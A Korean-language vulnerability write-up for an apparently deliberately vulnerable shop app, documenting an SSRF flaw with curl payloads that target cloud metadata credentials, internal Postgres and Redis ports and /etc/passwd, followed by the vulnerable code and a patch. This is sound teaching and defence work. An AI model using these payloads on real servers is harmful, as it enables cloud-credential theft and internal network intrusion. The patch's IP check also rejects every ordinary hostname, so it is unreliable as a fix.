# SSRF (Server-Side Request Forgery) — ShopPwn Write-up

## 개요
- **취약점:** Server-Side Request Forgery (CWE-918)
- **영향:** 내부 네트워크 탐색, 클라우드 메타데이터 탈취, 내부 서비스 접근
- **엔드포인트:** `POST /products/fetch-image`

## 재현 방법

### AWS 클라우드 메타데이터 탈취
```bash
curl -X POST http://localhost:8000/products/fetch-image \
  -d "url=http://169.254.169.254/latest/meta-data/"
# 응답: AWS 인스턴스 메타데이터 (IAM 자격증명 포함 가능)

curl -X POST http://localhost:8000/products/fetch-image \
  -d "url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
# 응답: IAM 역할 이름 → AWS Access Key, Secret Key 탈취 가능
```

### 내부 서비스 포트 스캔
```bash
# 내부 DB 포트 접근 시도
curl -X POST http://localhost:8000/products/fetch-image \
  -d "url=http://localhost:5432"

# 내부 Redis 접근
curl -X POST http://localhost:8000/products/fetch-image \
  -d "url=http://localhost:6379"

# 로컬 파일 읽기 (file:// 스킴)
curl -X POST http://localhost:8000/products/fetch-image \
  -d "url=file:///etc/passwd"
```

## 취약한 코드

### `app/vulns/ssrf.py`
```python
def fetch_url_vulnerable(url: str) -> str:
    """
    SSRF 취약: URL 검증 없이 서버에서 임의 URL 요청.
    """
    try:
        resp = http_requests.get(url, timeout=3, allow_redirects=True)
        return resp.text
    except Exception as e:
        return str(e)
```

### `app/routers/products.py`
```python
@router.post("/fetch-image")
async def fetch_image(url: str = Form(...)):
    """SSRF 취약: 서버에서 임의 URL 요청"""
    content = fetch_url_vulnerable(url)
    return JSONResponse({"content": content[:500]})
```

## 패치 코드
```python
from urllib.parse import urlparse
import ipaddress

ALLOWED_SCHEMES = {"http", "https"}
BLOCKED_HOSTS = {"localhost", "127.0.0.1", "0.0.0.0", "169.254.169.254"}

def is_safe_url(url: str) -> bool:
    try:
        parsed = urlparse(url)
        if parsed.scheme not in ALLOWED_SCHEMES:
            return False
        host = parsed.hostname
        if host in BLOCKED_HOSTS:
            return False
        # 내부 IP 범위 차단
        ip = ipaddress.ip_address(host)
        if ip.is_private or ip.is_loopback or ip.is_link_local:
            return False
    except Exception:
        return False
    return True

def fetch_url_safe(url: str) -> str:
    if not is_safe_url(url):
        return "허용되지 않는 URL입니다."
    resp = http_requests.get(url, timeout=3, allow_redirects=False)
    return resp.text
```

## 원인 / 영향 / 대응
- **원인:** 사용자가 제공한 URL을 아무런 검증 없이 서버 측에서 직접 요청
- **영향:** AWS/GCP 클라우드 메타데이터 탈취(자격증명 포함), 내부 네트워크 서비스 접근, 방화벽 우회, 내부 포트 스캔
- **대응:** URL 스킴/호스트 화이트리스트 검증, 내부 IP 범위 블랙리스트 적용, 리다이렉트 비활성화, 별도 네트워크 격리된 외부 요청 서비스 사용
